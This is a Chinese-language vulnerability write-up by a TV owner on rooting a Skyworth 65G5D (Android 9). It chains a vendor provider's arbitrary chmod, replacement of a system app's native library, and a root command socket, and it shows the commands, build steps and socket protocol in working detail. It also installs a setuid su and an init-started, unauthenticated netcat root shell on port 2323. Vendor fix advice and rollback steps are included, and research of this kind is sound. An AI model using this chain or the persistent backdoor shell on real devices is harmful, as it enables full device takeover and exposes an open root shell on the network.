# 创维 65G5D：从 system(1000) 到完整 root，以及开机自启的 root shell

> **责任声明**
> 全部操作在**我自己购买的这台电视**上完成：创维 65G5D（`1AA45_G5D` / 主板 `skyT963_8A001_P31` / Amlogic T963），
> 固件 `PPR1.180610.011.20241227`（`user/dev-keys`，Android 9 / SDK 28）。
>
> 目标是继续改造自己的电视（换桌面、去开机广告、装自己的播放器/工具），
> 属于**自有设备本地安全评估**，不针对任何第三方设备。
> 同类问题请**先报厂商**、给修复窗口，再谈披露。

本文是 [PRIVILEGE-AND-TAKEOVER.md](../../../PRIVILEGE-AND-TAKEOVER.md) 的续篇：
那一版止步于「system 身份 + 伪装开机项，改不了 `/system`」；
这一版把最后一段打通了 —— **uid 0 + 全 capability，并且开机自启**。

---

## 一、结论先看

三条新缺陷串起来就是 root：

| 编号 | 缺陷 | 起点 | 收益 |
|---|---|---|---|
| **V7** | `com.tianci.provider` 的 `chmod` 分支对任意路径生效 | 任意已装应用 / shell | 以 system(1000) 身份给**任意文件**改权限 |
| **V8** | `/data/app/<pkg>/lib` 下的 `.so` 属主是 `system`，被 V7 改 0777 后可被 shell 覆盖 | V7 + shell | 在 **uid 1000 的应用进程**里执行任意代码 |
| **V9** | `/dev/socket/cmdexecutor` 只校验 `SO_PEERCRED` 的 uid == 1000，之后用 `popen()` 以 **root** 执行 | V8 提供的 uid 1000 进程 | **root 命令执行** |

有了 root 之后，这台机器 `/` 是 system-as-root 且**没有 dm-verity / AVB 校验**，
`mount(2)` 直接 `MS_REMOUNT` 就能把 `/` 挂成 `rw` —— 于是能往 `/system` 里放东西，
把「一次性的 root 会话」变成「开机就在的 root shell」。

```
① V7  chmod 0777 /data/ccos                    （system 身份，把 root 目录变成可写）
② V7  chmod 0777 .../lib/arm/libmmkv.so        （把预装应用的库变成可写）
③ shell 覆盖该 .so 为 payload，冷启动应用
        → payload 在 uid 1000 进程里跑
④ V9  连 /dev/socket/cmdexecutor，发 "<pid>|<cmd>"
        → 服务端 popen()，以 root 执行 → 命令输出回写文件
⑤ root: mount -o remount,rw /（mount(2) 直接调）
        → 装 /system/bin/su、装 /system/etc/init/rshd.rc
        → 重启后 uid=0 + CapEff=0000003fffffffff 的 shell 自启
```

最终状态（重启后实测）：

```console
$ adb shell "echo id | toybox nc 127.0.0.1 2323"
uid=0(root) gid=0(root) groups=0(root),1000(system) context=u:r:shell:s0
Uid: 0 0 0 0
CapEff: 0000003fffffffff
```

---

## 二、基线（做这一步之前的样子）

| 项 | 值 |
| --- | --- |
| 系统 | Android 9 / SDK 28，`armv7l` 纯 32 位，内核 `4.9.113` |
| SELinux | **Permissive**（`ro.boot.selinux=permissive`） |
| 根文件系统 | system-as-root：`/dev/root` ext4 挂在 `/`，开机 `ro` |
| 校验 | **无** `ro.boot.veritymode` / `ro.boot.verifiedbootstate`（没开 verity/AVB） |
| `/data` | `nosuid`（所以 setuid 二进制放 `/data` 无效，必须进 `/system`） |
| ADB | 出厂 `service.adb.tcp.port=5555`、`ro.debuggable=0`、无 `su` |
| `kptr_restrict` | 2（不打算走内核路线） |

---

## 三、V7：那个 provider 真正危险的是 `chmod`

11 月只用到了它「以 system 身份 `mkdir` / `pm install` / `reboot`」这一面。
这次把 `cmdIndex` 对应的枚举（`SystemUtil$LINUX_CMD`）逐条试了一遍：

| cmdIndex | 枚举 | 实测 |
| --- | --- | --- |
| 0 | `CHMOD` | ✅ 任意路径生效 |
| 1 | `MV` | ❌ 被拒 / 无效 |
| 2 | `CP` | ❌ 被拒 / 无效 |
| 3 | `PING` | ❌ 被拒 / 无效 |
| 6 | `MKDIR` | ✅（11 月已验证） |

调用方式（`tools/sysprobe` 就是干这个的）：

```bash
# 把 /data/ccos 放开成 0777
adb shell am start -n com.dsh.sysprobe/.MainActivity \
  --ei cmdIndex 0 --es cmdParam "0777 /data/ccos"
```

为什么 `chmod` 比 `mkdir` 危险得多：`mkdir` 只能造新目录，
而 `chmod` 能改写**已有文件的权限**，包括 `/data/app` 下那些属主是 `system` 的 `.so`。
命令执行身份是 system(1000)，这些文件正好归它管 —— 这是一把万能钥匙。

> 另一个细节：厂商守护进程会把 `/data/ccos` 每次重置为 `0700 system:system`，
> 所以每次要往里放东西之前都得先 `chmod 0777` 一次。这也说明 V7 是「反复可用」的原语，不是一次性。

---

## 四、V8：把 `/data/app` 里的 `.so` 换成自己的

设备上预装的 `com.coocaa.aigc.home`（酷开的新版首页/内容聚合，**uid 1000 = system**）
装在 `/data/app/com.coocaa.aigc.home-<hash>/` 下，它的 native 库：

```console
$ adb shell ls -l /data/app/com.coocaa.aigc.home-*/lib/arm
-rwxrwxrwx 1 system system  325828 libmmkv.so          # ← V7 改过 0777
-rw-r--r-- 1 system system  939844 libffavc.so
...
```

链路：

1. V7 `chmod 0777 .../lib/arm/libmmkv.so`（不需要目录写权限，改的是文件本身）；
2. shell（uid 2000）`cat payload.so > libmmkv.so` 覆盖；
3. `am force-stop` + 重新拉起该应用 → 加载器 `dlopen` 这个库 → **payload 的 `constructor` 在 uid 1000 进程里执行**。

选 `libmmkv.so` 的原因：它是这个应用启动路径上**必然加载**的库。
先试过图片管线（`libccstatic-webp.so` / `libccimagepipeline.so` / `libpag.so`），
它们是懒加载，桌面不动图片时不触发，注入成功率很低。

> 为什么会成功两次：应用目录是 `/data/app/...`，不是 `/system`，
> 所以不需要先 root；需要的只是「把文件改成可写」这一下，而这一下正是 V7 给的。
> `<hash>` 每次重装会变，脚本里要按 `ls -d /data/app/com.coocaa.aigc.home-*` 取。

---

## 五、V9：`/dev/socket/cmdexecutor` —— 只认 uid 1000 的 root 执行器

```console
$ adb shell ls -l /dev/socket/cmdexecutor
srw-rw---- 1 root system 0 cmdexecutor
```

先按常规思路试：把 socket 改成 0666，然后从 shell（uid 2000）连——

```console
$ adb shell "chmod 666 /dev/socket/cmdexecutor"   # 需要 root 才能 chmod，此处仅示意
$ adb shell /data/local/tmp/cexec "id"
permission check fail
```

**服务端校验的是 `SO_PEERCRED` 里的 uid，不是文件权限**：只要对端不是 1000，直接回这句话。
这也解释了为什么必须先在 uid 1000 的进程里跑代码 —— V8 不是可选项，是 V9 的前置条件。

协议（用 Ghidra 反 `ce_decomp` 得到，再用客户端验证）：

```text
[2 字节小端长度][ "<pid>|<shell 命令>" ]
                          │
                          └─ 服务端 popen("<shell 命令>")，以 root 执行
```

两个坑：

- **长度前缀是小端 2 字节**，不是字符串、不是 4 字节；
- **回包后连接不关闭**。第一次 `read` 会阻塞到有数据，之后必须带 `MSG_DONTWAIT`（`0x40`），
  否则第二次 `read` 直接把进程卡死（这也是早期 daemon 方案失败的原因之一）。

执行身份：

```console
$ cat /data/local/tmp/root_id.txt
uid=0(root) gid=1000(system) groups=1000(system) context=u:r:cmdexecutor:s0
```

`cmdexecutor` 域、gid 仍是 system —— 但 **uid 0 + capability 齐全**，这就是真 root。

---

## 六、最小复现（自己动手）

工具源码在 [`tools/rootchain/`](../../../tools/rootchain/)，交叉编译用 LLVM：

```bash
# payload：注入 uid 1000 进程的 .so
clang --target=armv7a-linux-androideabi -nostdlib -shared -fPIC \
      -fuse-ld=lld -O2 -fno-builtin -o libpayload.so payload.c
# remount / su / cexec：静态 ELF
clang --target=armv7a-linux-androideabi -nostdlib -static \
      -fuse-ld=lld -O2 -fno-builtin -o rwmount remount.c
clang --target=armv7a-linux-androideabi -nostdlib -static \
      -fuse-ld=lld -O2 -fno-builtin -DRO -o romount remount.c
clang --target=armv7a-linux-androideabi -nostdlib -static \
      -fuse-ld=lld -O2 -fno-builtin -o su su.c
clang --target=armv7a-linux-androideabi -nostdlib -static \
      -fuse-ld=lld -O2 -fno-builtin -o cexec cexec.c
```

> 全部是**纯 syscall、无 libc、静态链接**的，因为目标机是 32 位 Android 9，
> 而且我们要在「没有 root、只有 system/shell」的环境里先把工具跑起来。

手工流程（等价于 `tools/rootchain/rootrun.sh`）：

```bash
D=$(adb shell 'ls -d /data/app/com.coocaa.aigc.home-*/lib/arm' | tr -d '\r')

# 1) V7：放开目录和目标库
adb shell am start -n com.dsh.sysprobe/.MainActivity --ei cmdIndex 0 \
          --es cmdParam "0777 /data/ccos"
adb shell am start -n com.dsh.sysprobe/.MainActivity --ei cmdIndex 0 \
          --es cmdParam "0777 $D/libmmkv.so"

# 2) 写命令 + 覆盖库 + 冷启动
adb shell "printf '%s' 'id; mount | grep \" / \"' > /data/ccos/rcmd; chmod 666 /data/ccos/rcmd"
adb shell "cat /sdcard/libpayload.so > $D/libmmkv.so"
adb shell am force-stop  com.coocaa.aigc.home
adb shell am start -n com.coocaa.aigc.home/.home.rootpage.HomeActivity
sleep 10

# 3) 收结果
adb shell cat /data/ccos/rout
```

`rootrun.sh` 做的就是这些 + 收尾（把原库还原、把桌面重新拉起），
避免应用长期跑在假库上。

---

## 七、永久化：把 `/` 挂成 `rw`，装真 root

### 7.1 重挂 `/`：toybox 不行，`mount(2)` 行

```console
$ adb shell "mount -o remount,rw /"
mount: / not user mountable in fstab
```

`/` 是 system-as-root（`/dev/root`），toybox 的 fstab 检查直接拒绝。
绕开它，直接调 `mount(2)`（`remount.c`，`flags=MS_REMOUNT(32)` / 加 `MS_RDONLY(1)` 还原）：

```console
$ adb shell /data/local/tmp/rwmount; mount | grep ' / '
/dev/root on / type ext4 (rw,seclabel,relatime,...)
$ adb shell /data/local/tmp/romount
/dev/root on / type ext4 (ro,seclabel,relatime,...)
```

`MS_REMOUNT` 不带 `MS_RDONLY` 就够，因为这块分区本来就没开 verity ——
**没有任何东西会校验 `/system` 的内容**，改完 `sync` 就是持久的。

> 踩过的坑：第一次往 `/system/bin` 写文件报 `Permission denied`，
> 复核时 `mount` 显示 `/` 已经回到 `ro`。教训是 **remount 之后要在同一次 root 会话里立刻写完**，
> 别跨会话，也别指望上一次的 `rw` 还在。

### 7.2 装 `su`：能用，但只是「半个 root」

```console
$ adb shell ls -l /system/bin/su
-rwsr-xr-x 1 root root 1568 /system/bin/su
$ adb shell /system/bin/su -c id
uid=0(root) gid=2000(shell) groups=2000(shell),... context=u:r:shell:s0
```

uid 是 0，但**读不了 `root:root 0600` 的文件、写不了 system 目录**：

```console
$ adb shell "/system/bin/su -c 'grep Cap /proc/self/status'"
CapEff: 0000000000000000
CapBnd: 00000000000000c0          # 只有 CAP_SETUID(7) | CAP_SETGID(6)
$ adb shell "/system/bin/su -c 'touch /data/sutest'"
touch: '/data/sutest': Permission denied
```

原因不在 `su` 自己，在 adbd：非 root 的 adbd 调 `drop_privileges()` 时
把 **bounding set 砍到只剩 `SETUID|SETGID`**，子进程再 setuid-root 也只能拿到这两位，
`CAP_DAC_OVERRIDE` 没有 → 文件权限检查照样拦。
（从 **App 进程** fork 出来的 `su` 不受这个限制，因为应用的 bounding set 是满的。）

### 7.3 `adb root` 这条路是死的（有证据）

先后把 `ro.debuggable=1`、再 `ro.secure=0` 写进 `/system/etc/prop.default`（init 最先加载的属性文件，
`/default.prop` 就是它的软链）并重启：

```console
$ adb shell getprop ro.debuggable      # 1
$ adb shell getprop ro.secure          # 0
$ adb root
restarting adbd as root
$ adb shell ps -A -o USER,NAME | grep adbd
shell        adbd                      # ← 还是降权了
```

`adb root` 的答复是「我要重启成 root」，但新起的 adbd 依旧降权 ——
说明这台 `user` 版固件的 adbd **没编 `ALLOW_ADBD_ROOT`**，属性怎么写都没用。
两个属性已还原成原值（`md5` 与备份一致），这条弯路不留痕迹。

### 7.4 最终方案：init 服务 + toybox netcat

init 启动的服务由 init 拉起，**bounding set 是满的**，这才是「真 root」的来源。
`/system/etc/init/rshd.rc`（全文）：

```text
service rshd /system/bin/toybox netcat -p 2323 -L /system/bin/sh -i
    class late_start
    user root
    group root system
    seclabel u:r:shell:s0
```

几点说明：

- 用 `toybox netcat -L`（每个连接 fork 一个 `sh -i`），**不要加 `-t`**：
  这个 toybox 版本会报 `No 'L' with 't'`；
- 没有 pty，所以连上时会先看到两行提示
  （`can't find: tty fd` / `won't have full job control`），不影响使用；
- `seclabel` 用 `u:r:shell:s0`：这台机器是 Permissive，域本来就不拦；
- 开机确认：

```console
$ adb shell getprop init.svc.rshd
running
$ adb shell "echo id | toybox nc 127.0.0.1 2323"
uid=0(root) gid=0(root) groups=0(root),1000(system) context=u:r:shell:s0
```

用法：

```bash
# 局域网直连（2323 无认证，注意暴露面）
telnet 192.168.31.124 2323

# 或借 adb 通道，不额外开放端口
adb shell "toybox nc 127.0.0.1 2323"
```

---

## 八、四种「root」的能力对比

| 来源 | uid | gid | `CapEff` | 能读 root 文件 | 能改 `/system` |
| --- | --- | --- | --- | --- | --- |
| `cmdexecutor`（V9） | 0 | 1000 | `3fffffffff` | ✅ | ✅（先 rwmount） |
| `rshd`（init 服务） | 0 | 0 | `3fffffffff` | ✅ | ✅（先 rwmount） |
| `su`（从 adb shell） | 0 | 2000 | `0`（`CapBnd=0xc0`） | ❌ | ❌ |
| `su`（从 App 进程） | 0 | 2000 | 满 | ✅ | ✅ |

**结论**：`/system/bin/su` 只对「已经能跑代码的 App」有意义；
PC 侧要全权，必须走 `cmdexecutor` 或 `rshd` 这两条 init/adbd 之外的 root 通道。

---

## 九、回滚与清理

这一步做完后，设备上只应该留下**两处**改动：

```console
$ adb shell ls -l /system/bin/su /system/etc/init/rshd.rc
-rwsr-xr-x 1 root root 1568 /system/bin/su
-rw-r--r-- 1 root root  151 /system/etc/init/rshd.rc
```

> 2026-12-15 追加：后续又做了四项系统级改造（防 OTA、去开机广告、TVDesk 放 `/system/app`、
> 禁用三个厂商常驻包），`/system` 上的改动从两处变成五处，完整清单和回滚方式见
> [system-tweaks.md](system-tweaks.md) 第 5 节。

要退回「11 月那版」的状态（注意：**不能用 `su` 做**，它没有 capability，`mount` 和删 `/system` 都会失败）：

```bash
# 走 rshd 的会话：rwmount → 删两个文件 → 挂回 ro
adb shell "printf '/data/local/tmp/rwmount; rm -f /system/bin/su /system/etc/init/rshd.rc; sync; /data/local/tmp/romount\nexit\n' | toybox nc 127.0.0.1 2323"
adb reboot
```

> `su` 从 adb shell 起来时 `CapEff=0`、`CapBnd=0xc0`，既没有 `CAP_SYS_ADMIN`（`mount`）
> 也没有 `CAP_DAC_OVERRIDE`（动 `/system` 里的 root 文件），所以清理动作必须在
> `cmdexecutor` 或 `rshd` 的会话里做。

本次收尾时已经做过的事（可对照核查）：

| 项 | 处理 |
| --- | --- |
| `com.coocaa.aigc.home` 的 6 个 `.so` | 全部还原成原始 `md5`，权限回 `0644 system:system` |
| `/data/ccos` 里我们放的东西 | 删除（备份库、payload 命令/输出、探针脚本） |
| `/` | 重新挂回 `ro` |
| `/data/system` | 收紧回 `0771` |
| `ro.debuggable` / `ro.secure` | 还原成原值（`md5` 与备份一致） |
| `packages.xml` | 曾被改成 `sharedUserId="1000"` 试图伪造 uid，PMS 重扫后自行恢复（探针 App 回到 `10037`） |

---

## 十、给厂商的修复建议（针对 V7~V9）

| 优先级 | 修什么 |
| --- | --- |
| **P0** | V7：provider 的 `call()` 校验 `Binder.getCallingUid()` + 命令白名单；**`chmod`/`cp`/`mv` 这类原语根本不该暴露** |
| **P0** | V9：`cmdexecutor` 只认 uid 就够了？不够 —— 还应校验 `SO_PEERCRED` 的 pid 属于哪个包/域，或改成只允许 `system_server` 调用；最好连 `popen` 都不要有 |
| **P0** | V8：`/data/app/<pkg>/lib` 允许 system 改权限 = 给 system 一把改别人代码的钥匙；安装后应设成不可变（immutable）或由 installd 独占属主 |
| **P1** | system-as-root 分区**开 dm-verity / AVB**（这台机器连 `ro.boot.veritymode` 都是空的），否则 `MS_REMOUNT` 一挂就是任意改 |
| **P1** | V5：出厂 `enforcing`，给 `shell` 域限 `set_prop(ctl_*)`、给 `untrusted_app` 限写 `/data/log` |
| **P2** | 别让非 root adbd 之外的东西也能当「root 代理」；`drop_privileges()` 是对的，问题在别的进程替他做了 root 的事 |

---

## 十一、时间线与证据

| 时间 | 事件 |
| --- | --- |
| 2026-10-21 ~ 10-22 | 摸清基线、dump `/system`、REA/jadx 逆 `SkySystemService.apk`，落 V1~V6 |
| 2026-11-15 | 复核 V1~V6；TVDesk 走 `bootintent.xml` 第 17 条进桌面 |
| 2026-12-14 | 逐条试 `cmdIndex` 枚举 → V7；`.so` 替换拿到 uid 1000 → V8；`cmdexecutor` 协议逆出 → V9 → root |
| 2026-12-14 | `MS_REMOUNT` 挂 rw，装 `su` + `rshd.rc`，重启验证开机自启的真 root；随后清理回滚痕迹 |

关键证据（本次采集）：

```console
# V9：cmdexecutor 以 root 执行
uid=0(root) gid=1000(system) groups=1000(system) context=u:r:cmdexecutor:s0

# V9：uid 不对就被拒
permission check fail

# rshd：开机自启的真 root
uid=0(root) gid=0(root) groups=0(root),1000(system) context=u:r:shell:s0
CapEff: 0000003fffffffff

# su（从 adb shell）：半个 root
uid=0(root) gid=2000(shell) ... CapEff: 0000000000000000 / CapBnd: 00000000000000c0
```

> 以上只适用于这一台（`1AA45_G5D` / `PPR1.180610.011.20241227`）。
> 同型号不同固件未必相同，换机后所有判据都要重测。
